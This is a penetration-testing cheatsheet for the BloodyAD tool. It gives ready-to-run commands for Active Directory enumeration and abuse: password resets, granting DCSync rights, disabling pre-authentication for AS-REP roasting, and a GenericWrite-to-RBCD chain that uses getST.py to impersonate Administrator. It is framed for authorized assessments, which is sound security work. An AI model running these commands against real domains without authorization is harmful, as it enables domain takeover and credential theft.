# BloodyAD

Back to [Cheatsheets](README.md) · Related: [Windows and Active Directory](windows-ad.md)

[BloodyAD](https://github.com/CravateRouge/bloodyAD) performs targeted LDAP and SAMR operations against a domain controller. It is useful for reading directory attributes and for abusing delegated permissions during an authorized Active Directory assessment.

> References: [BloodyAD notes — GenericWrite example](https://notes.incendium.rocks/pentesting-notes/windows-pentesting/tools/bloodyad#genericwrite-example) · [BloodyAD cheatsheet](https://sn0xs-organization.gitbook.io/notes/cheatsheets/bloodyad)

## Installation

Recommended installation in an isolated environment:

```bash
pipx install git+https://github.com/CravateRouge/bloodyAD
```

Kali Linux alternative:

```bash
sudo apt install bloodyad -y
```

Windows binaries are available from the official [BloodyAD releases](https://github.com/CravateRouge/bloodyAD/releases).

## Authentication

Password authentication:

```bash
bloodyAD -u '<USERNAME>' -d '<DOMAIN>' -p '<PASSWORD>' --host <DC_IP> <ACTION>
```

NT hash authentication:

```bash
bloodyAD -u '<USERNAME>' -d '<DOMAIN>' -p ':<NT_HASH>' --host <DC_IP> <ACTION>
```

Kerberos authentication using the current ticket cache:

```bash
bloodyAD --host <DC_FQDN> -d '<DOMAIN>' -k <ACTION>
```

## Enumeration

```bash
# Group members
bloodyAD -u '<USERNAME>' -d '<DOMAIN>' -p '<PASSWORD>' --host <DC_IP> \
  get object '<GROUP>' --attr member

# Domain password policy
bloodyAD -u '<USERNAME>' -d '<DOMAIN>' -p '<PASSWORD>' --host <DC_IP> \
  get object 'DC=<DOMAIN>,DC=<TLD>' --attr minPwdLength

# All domain users
bloodyAD -u '<USERNAME>' -d '<DOMAIN>' -p '<PASSWORD>' --host <DC_IP> \
  get children 'DC=<DOMAIN>,DC=<TLD>' --type user

# UserAccountControl flags
bloodyAD -u '<USERNAME>' -d '<DOMAIN>' -p '<PASSWORD>' --host <DC_IP> \
  get object '<TARGET_USER>' --attr userAccountControl

# DNS records
bloodyAD -u '<USERNAME>' -d '<DOMAIN>' -p '<PASSWORD>' --host <DC_IP> \
  get dnsDump
```

## Writable ACL Discovery

Find objects where the current account has write access, including permissions that may not appear in BloodHound:

```bash
bloodyAD -u '<USERNAME>' -d '<DOMAIN>' -p '<PASSWORD>' --host <DC_IP> \
  get writable --detail

# Include deleted objects
bloodyAD -u '<USERNAME>' -d '<DOMAIN>' -p '<PASSWORD>' --host <DC_IP> \
  get writable --include-del
```

## Common Write Operations

```bash
# Enable AS-REP roasting for an account
bloodyAD -u '<USERNAME>' -d '<DOMAIN>' -p '<PASSWORD>' --host <DC_IP> \
  add uac '<TARGET_USER>' DONT_REQ_PREAUTH

# Set a user's password
bloodyAD -u '<USERNAME>' -d '<DOMAIN>' -p '<PASSWORD>' --host <DC_IP> \
  set password '<TARGET_USER>' '<NEW_PASSWORD>'

# Add a user to a group
bloodyAD -u '<USERNAME>' -d '<DOMAIN>' -p '<PASSWORD>' --host <DC_IP> \
  add groupMember '<GROUP>' '<TARGET_USER>'

# Grant DCSync rights
bloodyAD -u '<USERNAME>' -d '<DOMAIN>' -p '<PASSWORD>' --host <DC_IP> \
  add dcsync '<TARGET_USER>'
```

## GenericWrite to RBCD

If a controlled user has `GenericWrite` over a computer account, BloodyAD can add Resource-Based Constrained Delegation (RBCD):

```bash
bloodyAD -d '<DOMAIN>' --host <DC_IP> \
  -u '<CONTROLLED_USER>' -p '<PASSWORD>' \
  add rbcd '<TARGET_COMPUTER>$' '<CONTROLLED_USER>'
```

```text
[+] <CONTROLLED_USER> can now impersonate users on <TARGET_COMPUTER>$ via S4U2Proxy
```

The delegation is only the setup step. Impersonation still requires an S4U2Proxy request, typically performed with Impacket's `getST.py`:

```bash
getST.py -spn cifs/<TARGET_HOST> -impersonate Administrator \
  -dc-ip <DC_IP> '<DOMAIN>/<CONTROLLED_USER>:<PASSWORD>'
```

Use the resulting ticket only within the authorized scope, and remove the delegation change during cleanup when the engagement allows it.

## Notes

* Confirm the exact source object and target object before modifying directory permissions.
* `GenericWrite` over a computer account can enable RBCD; `GenericWrite` over a user can allow attribute changes such as SPN or UAC updates.
* Prefer the least invasive operation that proves impact.
* Record the before-and-after state of every directory change.
* Do not publish credentials, hashes, or real domain data in these notes.
